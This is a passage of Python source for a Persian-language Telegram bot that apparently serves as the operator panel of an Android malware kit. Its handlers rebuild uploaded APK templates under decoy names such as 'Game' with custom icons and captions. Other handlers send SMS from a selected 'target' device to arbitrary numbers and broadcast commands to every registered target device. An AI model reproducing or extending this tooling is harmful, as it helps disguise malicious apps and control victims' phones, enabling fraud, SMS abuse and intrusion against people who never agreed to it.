            f"❌ خطای غیرمنتظره\n<code>{esc(str(e)[:300])}</code>",
            parse_mode="HTML",
            reply_markup=build_error_kb(),
        )
    finally:
        context.user_data.pop("build_in_progress", None)


async def _process_build_photo(update, context, build):
    photo = update.message.photo[-1]
    status = await update.message.reply_text("⏳ دانلود آیکون از تلگرام...")

    # ============ مرحله ۱: دانلود آیکون ============
    try:
        tg_file = await context.bot.get_file(photo.file_id)
        icon_raw = bytes(await tg_file.download_as_bytearray())
    except Exception as e:
        await status.edit_text(
            f"❌ دانلود آیکون ناموفق\n<code>{esc(str(e)[:200])}</code>\n\n"
            f"📸 یه عکس دیگه بفرست",
            parse_mode="HTML",
        )
        return

    # ============ مرحله ۲: آپلود آیکون به سرور ============
    try:
        await status.edit_text("⏳ آپلود آیکون به سرور...")
    except Exception:
        pass

    up = await api.upload_icon(icon_raw, "icon.png")
    if not isinstance(up, dict) or not up.get("ok"):
        err = up.get("error", "unknown") if isinstance(up, dict) else "unknown"
        await status.edit_text(
            f"❌ آپلود آیکون ناموفق\n<code>{esc(str(err)[:200])}</code>\n\n"
            f"📸 یه عکس دیگه بفرست",
            parse_mode="HTML",
        )
        return

    icon_path = (up.get("data") or {}).get("path", "")

    # ============ مرحله ۳: Build APK ============
    name = build.get("app_name", "Game")
    pkg = build.get("package_name") or make_package(name)
    file_name = build.get("file_name", "")
    caption_text = build.get("caption", "")

    try:
        await status.edit_text(
            f"🔨 در حال Build...\n\n"
            f"📱 {esc(name)}\n"
            f"📦 {esc(file_name or 'خودکار')}\n\n"
            f"⏳ این ممکنه تا ۲ دقیقه طول بکشه...",
            parse_mode="HTML",
        )
    except Exception:
        pass

    build_config = {
        "package_name": pkg,
        "app_name": name,
        "version_code": int(time.time()) % 100000,
        "version_name": "1.0.0",
        "icon_path": icon_path,
        "file_name": file_name,
        "caption": caption_text,
    }

    result = await api.build_apk({
        "template": build.get("template"),
        "config": build_config,
    })

    if not isinstance(result, dict) or not result.get("ok"):
        job = result.get("data") or {} if isinstance(result, dict) else {}
        err = job.get("error") or (result.get("error") if isinstance(result, dict) else None) or "unknown"

        # ذخیره برای تلاش مجدد
        context.user_data["last_build"] = {
            "template": build.get("template"),
            "template_id": build.get("template_id"),
            "app_name": name,
            "package_name": pkg,
            "file_name": file_name,
            "caption": caption_text,
            "icon_path": icon_path,
            "build_config": build_config,
        }

        await status.edit_text(
            fmt_build_error(str(err)[:900]),
            parse_mode="HTML",
            reply_markup=build_error_kb(),
        )
        context.user_data.pop("build", None)
        context.user_data.pop("build_state", None)
        return

    filename = (result.get("data") or {}).get("filename", "")
    if not filename:
        await status.edit_text("❌ Build برگشت فایلی نداد")
        context.user_data.pop("build", None)
        context.user_data.pop("build_state", None)
        return

    # ============ مرحله ۴: دانلود APK از سرور ============
    try:
        await status.edit_text(f"📥 دانلود APK... ({esc(filename)})", parse_mode="HTML")
    except Exception:
        pass

    blob = await api.download_apk(filename)
    if not blob:
        # ذخیره last_build برای تلاش مجدد
        context.user_data["last_build"] = {
            "template": build.get("template"),
            "template_id": build.get("template_id"),
            "app_name": name,
            "package_name": pkg,
            "file_name": file_name,
            "caption": caption_text,
            "icon_path": icon_path,
            "build_config": build_config,
            "filename": filename,
        }
        await status.edit_text(
            f"✅ Build موفق شد ولی دانلود ناموفق!\n\n"
            f"📄 <code>{esc(filename)}</code>\n\n"
            f"💡 از دکمه‌های زیر استفاده کن:",
            parse_mode="HTML",
            reply_markup=build_download_error_kb(filename),
        )
        context.user_data.pop("build", None)
        context.user_data.pop("build_state", None)
        return

    # ============ مرحله ۵: ارسال به تلگرام ============
    size_kb = len(blob) // 1024
    size_mb = len(blob) / (1024 * 1024)
    size_str = f"{size_mb:.2f} MB" if size_mb >= 1 else f"{size_kb} KB"

    # ساخت caption نهایی
    if caption_text:
        final_caption = caption_text
    else:
        final_caption = fmt_build_caption(name, filename, len(blob), pkg)

    # اگر caption خیلی بلنده، کوتاه کن
    if len(final_caption) > 1024:
        final_caption = final_caption[:1021] + "..."

    # تلاش برای ارسال با thumbnail
    try:
        kb_result = InlineKeyboardMarkup([
            [InlineKeyboardButton("🔨 ساخت مجدد", callback_data="a:build_start"),
             InlineKeyboardButton("📦 APKها", callback_data="a:built_list")],
            [InlineKeyboardButton("🏠 منو", callback_data="m:main")],
        ])

        await update.message.reply_document(
            document=io.BytesIO(blob),
            filename=filename,
            caption=final_caption,
            parse_mode="HTML",
            thumbnail=io.BytesIO(icon_raw) if len(icon_raw) < 200_000 else None,
            reply_markup=kb_result,
        )
        with suppress(Exception):
            await status.delete()

    except BadRequest as e:
        # تلاش با HTML escape
        if "parse entities" in str(e).lower():
            try:
                escaped_caption = esc(caption_text) if caption_text else final_caption
                await update.message.reply_document(
                    document=io.BytesIO(blob),
                    filename=filename,
                    caption=escaped_caption[:1024],
                    parse_mode="HTML",
                )
                with suppress(Exception):
                    await status.delete()
            except Exception as e2:
                await _handle_send_error(update, context, status, filename, blob, size_mb, e2, build, name, pkg, file_name, caption_text, icon_path, build_config)
        else:
            await _handle_send_error(update, context, status, filename, blob, size_mb, e, build, name, pkg, file_name, caption_text, icon_path, build_config)
    except Exception as e:
        await _handle_send_error(update, context, status, filename, blob, size_mb, e, build, name, pkg, file_name, caption_text, icon_path, build_config)

    # ذخیره last_build (برای ساخت مجدد)
    context.user_data["last_build"] = {
        "template": build.get("template"),
        "template_id": build.get("template_id"),
        "app_name": name,
        "package_name": pkg,
        "file_name": file_name,
        "caption": caption_text,
        "icon_path": icon_path,
        "build_config": build_config,
        "filename": filename,
    }

    # پاک کردن state
    context.user_data.pop("build", None)
    context.user_data.pop("build_state", None)


async def _handle_send_error(update, context, status, filename, blob, size_mb, e,
                              build, name, pkg, file_name, caption_text, icon_path, build_config):
    """وقتی ارسال فایل به تلگرام خطا داد"""
    hint = ""
    if size_mb > 50:
        hint = "\n\n💡 حجم بیشتر از 50MB (محدودیت تلگرام)"

    await status.edit_text(
        f"❌ APK ساخته شد ولی ارسال ناموفق!\n\n"
        f"📄 <code>{esc(filename)}</code>\n"
        f"📏 {size_mb:.2f} MB{hint}\n\n"
        f"خطا: <code>{esc(str(e)[:200])}</code>",
        parse_mode="HTML",
        reply_markup=build_send_error_kb(filename, size_mb),
    )

    context.user_data["last_build"] = {
        "template": build.get("template"),
        "template_id": build.get("template_id"),
        "app_name": name,
        "package_name": pkg,
        "file_name": file_name,
        "caption": caption_text,
        "icon_path": icon_path,
        "build_config": build_config,
        "filename": filename,
    }
    context.user_data.pop("build", None)
    context.user_data.pop("build_state", None)


# ==================== SMS Flow Handler ====================

async def handle_sms_text(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """پردازش متن برای ارسال SMS"""
    if context.user_data.get("sms_state") != "input":
        return

    tid = context.user_data.get("sms_target")
    if not tid:
        return

    text = (update.message.text or "").strip()
    parts = text.split(maxsplit=1)
    if len(parts) < 2:
        await update.message.reply_text(
            "⚠️ فرمت درست: <code>09121234567 متن پیام</code>\n"
            "دوباره امتحان کن",
            parse_mode="HTML",
        )
        return

    phone = parts[0].strip()
    msg = parts[1].strip()

    if not phone or not msg:
        await update.message.reply_text("⚠️ شماره و متن لازمه")
        return

    result = await api.send_sms(tid, phone, msg)
    if isinstance(result, dict) and result.get("ok"):
        await update.message.reply_text(
            f"✅ <b>SMS ارسال شد</b>\n\n"
            f"📞 {esc(phone)}\n"
            f"💬 {esc(msg[:100])}",
            parse_mode="HTML",
            reply_markup=back_kb(f"t:sms:{tid}"),
        )
    else:
        err = result.get("error", "unknown") if isinstance(result, dict) else "unknown"
        await update.message.reply_text(f"❌ خطا: {esc(str(err))}", parse_mode="HTML")

    context.user_data.pop("sms_state", None)
    context.user_data.pop("sms_target", None)


# ==================== Broadcast Flow Handler ====================

async def handle_broadcast_text(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """پردازش متن برای Broadcast"""
    if context.user_data.get("broadcast_state") != "text":
        return

    msg = (update.message.text or "").strip()
    if not msg:
        return

    targets = await api.get_targets()
    if not isinstance(targets, list) or not targets:
        await update.message.reply_text("📭 دستگاهی نیست")
        context.user_data.pop("broadcast_state", None)
        return

    count = 0
    for t in targets:
        r = await api.send_command(t["id"], "broadcast", {"message": msg})
        if isinstance(r, dict) and r.get("ok"):
            count += 1

    await update.message.reply_text(
        f"📡 <b>Broadcast</b>\n\n"
        f"به {count} از {len(targets)} دستگاه ارسال شد",
        parse_mode="HTML",
        reply_markup=back_kb("m:sec"),
    )
    context.user_data.pop("broadcast_state", None)


# ==================== Upload Template Handler ====================

async def cmd_upload_template(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """آپلود فایل APK به عنوان template"""
    doc = update.message.document
    if not doc:
        await update.message.reply_text("📤 یه فایل APK بفرست")
        return

    if not doc.file_name.lower().endswith(".apk"):
        await update.message.reply_text("⚠️ فقط فایل .apk مجازه")
        return

    status = await update.message.reply_text("⏳ آپلود Template...")

    try:
        tg_file = await context.bot.get_file(doc.file_id)
        raw = bytes(await tg_file.download_as_bytearray())
    except Exception as e:
        await status.edit_text(f"❌ خطا در دریافت: {esc(str(e)[:200])}", parse_mode="HTML")
        return

    result = await api.upload_template(raw, doc.file_name)
    if isinstance(result, dict) and result.get("ok"):
        data = result.get("data", {})
        size_mb = data.get("size", 0) / (1024 * 1024)
        await status.edit_text(
            f"✅ <b>آپلود موفق</b>\n\n"
            f"📋 {esc(data.get('name', '?'))}\n"
            f"📏 {size_mb:.2f} MB",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup([
                [InlineKeyboardButton("🔨 Build کن", callback_data=f"a:build_tpl:{data.get('id', 0)}")],
                [InlineKeyboardButton("📋 لیست Templateها", callback_data="a:tpl_list"),
                 InlineKeyboardButton("🏠 منو", callback_data="m:main")],
            ]),
        )
    else:
        err = result.get("error", "unknown") if isinstance(result, dict) else "unknown"
        await status.edit_text(f"❌ خطا: {esc(str(err))}", parse_mode="HTML")


# ==================== Master Text Router (ادامه) ====================

async def handle_any_text(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """روتر مرکزی برای همه‌ی متن‌ها"""
    if context.user_data.get("build_state") in ("name", "filename", "caption"):
        await handle_build_text(update, context)
        return

    if context.user_data.get("sms_state") == "input":
        await handle_sms_text(update, context)
        return

    if context.user_data.get("broadcast_state") == "text":
        await handle_broadcast_text(update, context)
        return

    # متن بی‌ربط — نادیده بگیر (یا راهنما)
    # await update.message.reply_text("💡 از منو استفاده کن")


# ==================== Master Photo Router ====================

async def handle_any_photo(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """روتر مرکزی برای همه‌ی عکس‌ها"""
    if context.user_data.get("build_state") == "icon":
        await handle_build_photo(update, context)
        return
    # عکس بی‌ربط — نادیده بگیر


# ==================== Master Document Router ====================

async def handle_any_document(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """روتر مرکزی برای همه‌ی فایل‌ها"""
    doc = update.message.document
    if not doc:
        return

    # فایل APK → template
    if doc.file_name.lower().endswith(".apk"):
        await cmd_upload_template(update, context)
        return

    # فایل دیگر → نادیده
    await update.message.reply_text(
        "📎 فقط فایل‌های .apk قبول می‌شن"
    )


# ==================== Compatibility Aliases (برای کدهای قدیمی) ====================

async def handle_callback_compat(update, context):
    """alias برای handle_callback"""
    await handle_callback(update, context)


async def on_error(update: object, context: ContextTypes.DEFAULT_TYPE):
    """global error handler"""
    log.exception("Update %s caused error", update)
    try:
        err_msg = f"❌ <b>خطا</b>\n<code>{esc(str(context.error)[:500])}</code>"
        await context.bot.send_message(ADMIN_ID, err_msg, parse_mode="HTML")
    except Exception:
        pass
